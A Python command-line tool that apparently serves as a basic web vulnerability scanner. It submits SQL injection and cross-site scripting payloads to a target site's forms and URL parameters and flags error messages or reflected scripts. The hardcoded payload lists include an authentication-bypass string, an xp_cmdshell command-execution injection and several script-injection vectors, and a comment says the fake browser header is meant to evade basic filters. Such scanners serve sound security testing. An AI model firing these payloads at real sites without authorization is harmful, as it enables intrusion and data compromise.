import argparse
import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse
from colorama import init, Fore, Style

# Initialize colorama for colored terminal output
init(autoreset=True)

# Extended Common SQL Injection Payloads
SQLI_PAYLOADS = [
    "'",
    "\"",
    "''",
    "\"\"",
    "' OR 1=1--",
    "\" OR 1=1--",
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "admin' --",
    "'; EXEC xp_cmdshell('dir');--",
]

# Common SQL Error Messages indicating a vulnerability
SQL_ERRORS = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark after the character string",
    "quoted string not properly terminated",
    "sqlexception",
    "syntax error",
    "fatal error",
    "ora-01756"
]

# Common XSS Payloads
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<script>alert(1)</script>",
    "\"<script>alert(1)</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg/onload=alert('XSS')>",
    "javascript:alert('XSS')",
]

class VulnScanner:
    def __init__(self, target_url):
        self.target_url = target_url
        self.session = requests.Session()
        # Set a standard User-Agent to avoid being blocked by basic filters
        self.session.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"

    def get_all_forms(self, url):
        """Finds and returns all forms from the provided HTML content."""
        try:
            res = self.session.get(url, timeout=10)
            soup = BeautifulSoup(res.content, "html.parser")
            return soup.find_all("form")
        except requests.RequestException as e:
            print(f"{Fore.RED}[!] Error connecting to {url}: {e}")
            return []

    def form_details(self, form):
        """Extracts useful information from an HTML form."""
        details = {}
        # Get the form action (target URL)
        action = form.attrs.get("action", "").lower()
        # Get the form method (POST, GET, etc.)
        method = form.attrs.get("method", "get").lower()
        
        # Get all input details
        inputs = []
        for input_tag in form.find_all("input"):
            input_type = input_tag.attrs.get("type", "text")
            input_name = input_tag.attrs.get("name")
            input_value = input_tag.attrs.get("value", "")
            inputs.append({"type": input_type, "name": input_name, "value": input_value})
            
        details["action"] = action
        details["method"] = method
        details["inputs"] = inputs
        return details

    def submit_form(self, form_details, url, value):
        """Submits a form with the specified payload value."""
        target_url = urljoin(url, form_details["action"])
        inputs = form_details["inputs"]
        data = {}
        
        for input_field in inputs:
            # Set the payload to text or search fields
            if input_field["type"].lower() in ["text", "search", "password", "email", "hidden"]:
                if input_field["name"]:
                    data[input_field["name"]] = value
            elif input_field["type"].lower() == "submit":
                if input_field["name"]:
                    data[input_field["name"]] = input_field["value"]
                    
        try:
            if form_details["method"] == "post":
                return self.session.post(target_url, data=data, timeout=10)
            else:
                return self.session.get(target_url, params=data, timeout=10)
        except requests.RequestException:
            return None

    def scan_sqli(self):
        """Scans the target URL for SQL Injection vulnerabilities."""
        print(f"{Fore.CYAN}\n[*] Starting SQL Injection Scan on {self.target_url}")
        forms = self.get_all_forms(self.target_url)
        print(f"[*] Found {len(forms)} forms on {self.target_url}.")
        
        is_vulnerable = False
        
        # Test forms
        for i, form in enumerate(forms):
            form_info = self.form_details(form)
            for payload in SQLI_PAYLOADS:
                res = self.submit_form(form_info, self.target_url, payload)
                if not res:
                    continue
                
                content = res.content.decode(errors='ignore').lower()
                for error in SQL_ERRORS:
                    if error in content:
                        print(f"{Fore.RED}[+] SQL Injection vulnerability detected in form #{i + 1}!")
                        print(f"{Fore.YELLOW}[*] Payload: {payload}")
                        print(f"{Fore.YELLOW}[*] Action URL: {urljoin(self.target_url, form_info['action'])}")
                        print(f"{Fore.YELLOW}[*] Match Error: {error}")
                        is_vulnerable = True
                        break
                if is_vulnerable:
                    break
        
        # Test URL parameters
        parsed_url = urlparse(self.target_url)
        if parsed_url.query:
            query_params = parsed_url.query.split('&')
            print(f"[*] Testing URL parameters for SQL injection...")
            for payload in SQLI_PAYLOADS:
                for param in query_params:
                    if "=" in param:
                        key, val = param.split('=', 1)
                        # Append the payload to the original value
                        new_query = self.target_url.replace(f"{key}={val}", f"{key}={val}{payload}")
                        try:
                            res = self.session.get(new_query, timeout=10)
                            content = res.content.decode(errors='ignore').lower()
                            for error in SQL_ERRORS:
                                if error in content:
                                    print(f"{Fore.RED}[+] SQL Injection vulnerability detected in URL parameter '{key}'!")
                                    print(f"{Fore.YELLOW}[*] Payload URL: {new_query}")
                                    print(f"{Fore.YELLOW}[*] Match Error: {error}")
                                    is_vulnerable = True
                                    break
                        except requests.RequestException:
                            pass
                        
                        if is_vulnerable:
                            break
                if is_vulnerable:
                    break

        if not is_vulnerable:
            print(f"{Fore.GREEN}[-] No SQL Injection vulnerabilities detected.")

    def scan_xss(self):
        """Scans the target URL for Cross-Site Scripting (XSS) vulnerabilities."""
        print(f"{Fore.CYAN}\n[*] Starting XSS Scan on {self.target_url}")
        forms = self.get_all_forms(self.target_url)
        print(f"[*] Found {len(forms)} forms on {self.target_url}.")
        
        is_vulnerable = False
        
        # Test forms for XSS
        for i, form in enumerate(forms):
            form_info = self.form_details(form)
            for payload in XSS_PAYLOADS:
                res = self.submit_form(form_info, self.target_url, payload)
                if not res:
                    continue
                
                # We do not convert to lower case because payload can be case-sensitive
                content = res.content.decode(errors='ignore')
                if payload in content:
                    print(f"{Fore.RED}[+] XSS vulnerability detected in form #{i + 1}!")
                    print(f"{Fore.YELLOW}[*] Action URL: {urljoin(self.target_url, form_info['action'])}")
                    print(f"{Fore.YELLOW}[*] Payload Reflected: {payload}")
                    is_vulnerable = True
                    break
        
        # Test URL parameters for XSS
        parsed_url = urlparse(self.target_url)
        if parsed_url.query:
            query_params = parsed_url.query.split('&')
            print(f"[*] Testing URL parameters for XSS...")
            for payload in XSS_PAYLOADS:
                for param in query_params:
                    if "=" in param:
                        key, val = param.split('=', 1)
                        # Replace the value with the payload entirely for XSS
                        new_query = self.target_url.replace(f"{key}={val}", f"{key}={payload}")
                        try:
                            res = self.session.get(new_query, timeout=10)
                            content = res.content.decode(errors='ignore')
                            if payload in content:
                                print(f"{Fore.RED}[+] XSS vulnerability detected in URL parameter '{key}'!")
                                print(f"{Fore.YELLOW}[*] Payload URL: {new_query}")
                                is_vulnerable = True
                                break
                        except requests.RequestException:
                            pass
                        
                        if is_vulnerable:
                            break
                if is_vulnerable:
                    break
                    
        if not is_vulnerable:
            print(f"{Fore.GREEN}[-] No XSS vulnerabilities detected.")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Basic SQLi and XSS Detection Tool")
    parser.add_argument("-u", "--url", required=True, help="Target URL (e.g., http://example.com/login.php)")
    parser.add_argument("--sqli", action="store_true", help="Scan for SQL Injection only")
    parser.add_argument("--xss", action="store_true", help="Scan for XSS only")
    
    args = parser.parse_args()
    
    print(f"{Style.BRIGHT}{Fore.MAGENTA}======================================")
    print(f"{Style.BRIGHT}{Fore.MAGENTA}  Basic Web Vulnerability Scanner")
    print(f"{Style.BRIGHT}{Fore.MAGENTA}======================================{Style.RESET_ALL}")
    
    scanner = VulnScanner(args.url)
    
    # Run both if neither specific flag is used, or if specifically requested
    if args.sqli:
        scanner.scan_sqli()
    elif args.xss:
        scanner.scan_xss()
    else:
        scanner.scan_sqli()
        scanner.scan_xss()
